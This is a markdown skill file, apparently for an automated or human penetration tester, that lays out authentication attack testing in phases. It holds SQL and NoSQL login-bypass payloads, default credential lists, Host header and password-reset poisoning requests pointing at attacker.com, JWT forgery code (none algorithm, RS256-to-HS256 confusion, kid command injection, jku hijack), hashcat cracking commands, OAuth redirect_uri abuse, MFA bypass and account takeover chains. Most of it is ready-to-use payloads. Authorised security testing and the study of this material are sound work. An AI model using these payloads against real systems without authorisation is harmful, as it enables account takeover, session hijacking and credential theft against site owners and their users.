---
name: auth-testing
description: "Deep authentication and session security testing: login bypass, password reset flaws, session management, JWT attacks, OAuth/OIDC vulnerabilities, MFA bypass, account takeover chains, and credential stuffing protection testing."
---

# Authentication & Session Security Testing

Comprehensive authentication testing based on OWASP Testing Guide, real-world bug bounty findings, and security research.

## References

- OWASP Testing Guide - Authentication
- PortSwigger Web Security Academy
- Bug bounty writeups (HackerOne, Bugcrowd)
- "Advanced OAuth Attacks" - Black Hat

---

## PHASE 1: Reconnaissance

### 1.1 Authentication Surface Mapping

- [ ] Login endpoints (web, API, mobile)
- [ ] Registration/signup flows
- [ ] Password reset mechanisms
- [ ] "Remember me" functionality
- [ ] Social login (OAuth/OIDC)
- [ ] SSO/SAML endpoints
- [ ] MFA enrollment/verification
- [ ] API authentication (tokens, keys)
- [ ] Session management endpoints

### 1.2 Technology Detection

```bash
# Check for auth frameworks
- JWT tokens in responses/cookies
- OAuth parameters (client_id, redirect_uri)
- SAML endpoints (/saml/sso, /saml/acs)
- Session cookie names (JSESSIONID, PHPSESSID, ASP.NET_SessionId)
```

---

## PHASE 2: Login Bypass

### 2.1 SQL Injection on Login

```sql
-- Username field
admin'--
admin'#
admin'/*
' OR '1'='1'--
' OR '1'='1'#
' OR '1'='1'/*
') OR ('1'='1'--
') OR ('1'='1'/*
admin' OR '1'='1
admin' OR 1=1--
admin' OR 1=1#

-- Password field
' OR '1'='1
' OR '1'='1'--
anything' OR '1'='1
```

### 2.2 NoSQL Injection on Login

```json
// MongoDB
{"username": {"$gt": ""}, "password": {"$gt": ""}}
{"username": {"$ne": ""}, "password": {"$ne": ""}}
{"username": "admin", "password": {"$regex": "^.*"}}
{"username": {"$in": ["admin"]}, "password": {"$gt": ""}}
{"$where": "this.username == 'admin'"}
```

**URL Parameters:**
```
username[$ne]=invalid&password[$ne]=invalid
username[$gt]=&password[$gt]=
username=admin&password[$regex]=.*
```

### 2.3 Authentication Logic Flaws

**Response Manipulation:**
```json
// Original response
{"success": false, "message": "Invalid credentials"}

// Modify to
{"success": true, "message": "Login successful"}
```

**Parameter Manipulation:**
```
# Try adding/modifying parameters
?admin=true
?role=admin
?authenticated=1
?verified=true
```

**HTTP Method Bypass:**
```bash
# If POST is blocked, try other methods
GET /admin
PUT /admin
PATCH /admin
```

**Case Sensitivity:**
```
username=Admin (vs admin)
username=ADMIN
```

### 2.4 Default Credentials

```
admin:admin
admin:password
admin:123456
administrator:administrator
root:root
root:toor
test:test
guest:guest
user:user
demo:demo
```

### 2.5 Null/Empty Password

```
username=admin&pass=
username=admin&pass=null
username=admin (no password param)
```

---

## PHASE 3: Password Reset Vulnerabilities

### 3.1 Token Analysis

**Token Predictability:**
```python
# Collect multiple reset tokens
token1 = "a1b2c3d4"
token2 = "a1b2c3d5"
token3 = "a1b2c3d6"
# Check for sequential/predictable patterns
```

**Token Entropy Check:**
```bash
# Token should be at least 128 bits of entropy
# Check length and character set
echo -n "token" | wc -c
```

### 3.2 Host Header Injection

```http
POST /reset-password HTTP/1.1
Host: attacker.com
...
email=victim@example.com

# Variations
Host: target.com
X-Forwarded-Host: attacker.com

Host: target.com
Host: attacker.com

Host: attacker.com:443
X-Forwarded-Host: target.com
```

### 3.3 Password Reset Poisoning

```http
# Parameter pollution
email=victim@example.com&email=attacker@example.com

# Array injection
email[]=victim@example.com&email[]=attacker@example.com

# CC/BCC injection
email=victim@example.com%0a%0dcc:attacker@example.com
email=victim@example.com,attacker@example.com
```

### 3.4 Token Reuse

- [ ] Can token be used multiple times?
- [ ] Is token invalidated after password change?
- [ ] Is token invalidated after expiry?
- [ ] Can old token work after new one is requested?

### 3.5 Token Leakage

- [ ] Token in URL (Referer leakage)
- [ ] Token in response body
- [ ] Token in email headers
- [ ] Token predictable from timestamp/user data

### 3.6 Rate Limiting

```bash
# Test for rate limiting
for i in {1..100}; do
  curl -X POST https://target.com/reset \
    -d "email=victim@example.com"
done
```

---

## PHASE 4: Session Management

### 4.1 Session Token Analysis

**Cookie Attributes:**
```
- HttpOnly: prevents XSS access
- Secure: HTTPS only
- SameSite: CSRF protection
- Domain: scope of cookie
- Path: scope of cookie
- Expires/Max-Age: session duration
```

**Check command:**
```bash
curl -sI https://target.com/login -c - | grep -i set-cookie
```

### 4.2 Session Fixation

```
1. Attacker gets session ID: SESSION=abc123
2. Attacker sends link to victim: https://target.com?SESSION=abc123
3. Victim logs in with attacker's session
4. Attacker now has access to victim's session
```

**Test:**
```bash
# Get pre-auth session
curl -c cookies.txt https://target.com/login

# Login with that session
curl -b cookies.txt -d "user=test&pass=test" https://target.com/login

# Check if session ID changed after login
# (should change for security)
```

### 4.3 Session Timeout

- [ ] Session expires after inactivity?
- [ ] Session expires after logout?
- [ ] Absolute session timeout exists?
- [ ] Session invalidated server-side?

### 4.4 Concurrent Sessions

```
# Test if multiple sessions allowed
1. Login on browser A
2. Login on browser B
3. Check if both sessions work
4. Check for notification of new login
```

### 4.5 Session Invalidation

```
# After logout:
- [ ] Can old session token be reused?
- [ ] Is token invalidated server-side?

# After password change:
- [ ] Are all sessions invalidated?
- [ ] Can old sessions still access?
```

---

## PHASE 5: JWT Attacks

### 5.1 None Algorithm Attack

```python
import jwt
import base64

# Original token
token = "eyJhbGciOiJIUzI1NiJ9.eyJ1c2VyIjoidGVzdCJ9.SIGNATURE"

# Decode header
header = {"typ": "JWT", "alg": "none"}

# Modify payload
payload = {"user": "admin"}

# Create token with no signature
new_token = base64.b64encode(json.dumps(header).encode()).decode().rstrip('=')
new_token += '.'
new_token += base64.b64encode(json.dumps(payload).encode()).decode().rstrip('=')
new_token += '.'
```

### 5.2 Algorithm Confusion (RS256 to HS256)

```python
# If server uses RS256 but accepts HS256
# Use public key as HMAC secret

import jwt

public_key = open('public.pem').read()
payload = {"user": "admin"}

# Sign with public key as HMAC secret
token = jwt.encode(payload, public_key, algorithm='HS256')
```

### 5.3 Weak Secret Brute Force

```bash
# Using jwt_tool
python3 jwt_tool.py <token> -C -d wordlist.txt

# Using hashcat
hashcat -a 0 -m 16500 jwt.txt wordlist.txt

# Common weak secrets
secret
password
123456
changeme
supersecret
jwt_secret
```

### 5.4 JWK Header Injection

```json
{
  "typ": "JWT",
  "alg": "RS256",
  "jwk": {
    "kty": "RSA",
    "n": "attacker_modulus",
    "e": "AQAB"
  }
}
```

### 5.5 KID (Key ID) Injection

```json
// Path traversal
{"alg": "HS256", "kid": "../../dev/null"}

// SQL injection
{"alg": "HS256", "kid": "' UNION SELECT 'secret'--"}

// Command injection
{"alg": "HS256", "kid": "| whoami"}
```

### 5.6 JKU/X5U Header Attacks

```json
// Point to attacker-controlled JWKS
{
  "alg": "RS256",
  "jku": "https://attacker.com/.well-known/jwks.json"
}
```

### 5.7 Claim Tampering

```json
// Modify claims
{
  "sub": "admin",
  "role": "administrator",
  "is_admin": true,
  "exp": 9999999999
}
```

---

## PHASE 6: OAuth/OIDC Vulnerabilities

### 6.1 Redirect URI Manipulation

```
# Open redirect via redirect_uri
?redirect_uri=https://attacker.com
?redirect_uri=https://target.com.attacker.com
?redirect_uri=https://target.com@attacker.com
?redirect_uri=https://target.com%40attacker.com
?redirect_uri=https://attacker.com/callback?target.com
?redirect_uri=https://target.com/callback/../../../attacker
?redirect_uri=//attacker.com
?redirect_uri=https://target.com#@attacker.com
```

### 6.2 State Parameter Issues

```
# Missing state (CSRF)
# Check if state is validated
# Try reusing state values
# Try predictable state values
```

### 6.3 Token Leakage

```
# Check for token in:
- URL fragment (#access_token=xxx)
- URL query string (?access_token=xxx)
- Referer header
- Browser history
- Server logs
```

### 6.4 Scope Escalation

```
# Request additional scopes
?scope=openid profile email admin
?scope=read write delete admin
```

### 6.5 Client Secret Exposure

```
# Check for client_secret in:
- JavaScript files
- Mobile app decompilation
- API responses
- Error messages
```

### 6.6 Authorization Code Injection

```
# PKCE bypass
# Reuse authorization codes
# Race conditions on code exchange
```

---

## PHASE 7: MFA Bypass

### 7.1 Direct Endpoint Access

```bash
# Try accessing protected resources without MFA
/dashboard (after first factor, before MFA)
/api/user (with session but no MFA)
```

### 7.2 Response Manipulation

```json
// Modify MFA verification response
{"mfa_required": false}
{"mfa_verified": true}
```

### 7.3 Backup Code Attacks

```
# Brute force backup codes
# Check for rate limiting
# Check code format and entropy
```

### 7.4 SMS/Email OTP Issues

```
# OTP in response
# OTP brute force (4-6 digits)
# OTP reuse
# Race conditions
# OTP sent to attacker-controlled number
```

### 7.5 TOTP Bypass

```
# Multiple valid time windows
# No rate limiting on verification
# Shared secret exposure
# Fallback to weaker methods
```

### 7.6 MFA Fatigue Attack

```
# Spam push notifications
# User eventually approves
```

---

## PHASE 8: Account Takeover Chains

### 8.1 Email Change + Password Reset

```
1. Change email to attacker's email
2. Request password reset
3. Reset password via attacker's email
```

### 8.2 OAuth + Account Linking

```
1. Create account with victim's email (unverified)
2. Link OAuth provider
3. OAuth login bypasses email verification
```

### 8.3 Session Fixation + XSS

```
1. Fix victim's session
2. Use XSS to steal fixed session data
3. Access victim's account
```

### 8.4 IDOR + Sensitive Data

```
1. Find IDOR in account settings
2. Retrieve password reset token
3. Reset victim's password
```

---

## PHASE 9: User Enumeration

### 9.1 Login Error Messages

```
"User not found" vs "Invalid password"
Different response times
Different response codes
Different response lengths
```

### 9.2 Registration Check

```
# Try registering with existing email
"Email already registered"
```

### 9.3 Password Reset

```
# Different responses for valid/invalid emails
"Reset email sent" vs "User not found"
```

### 9.4 Timing Attacks

```python
import time
import requests

def check_user(username):
    start = time.time()
    requests.post(url, data={"username": username, "password": "test"})
    return time.time() - start

# Valid users may take longer (password hash comparison)
```

---

## Completion Checklist

- [ ] All auth endpoints tested for injection
- [ ] Password reset flow fully analyzed
- [ ] Session management thoroughly tested
- [ ] JWT tokens analyzed and attacked
- [ ] OAuth/OIDC flow tested
- [ ] MFA bypass attempted
- [ ] User enumeration checked
- [ ] Account takeover chains explored
- [ ] All findings have working PoC
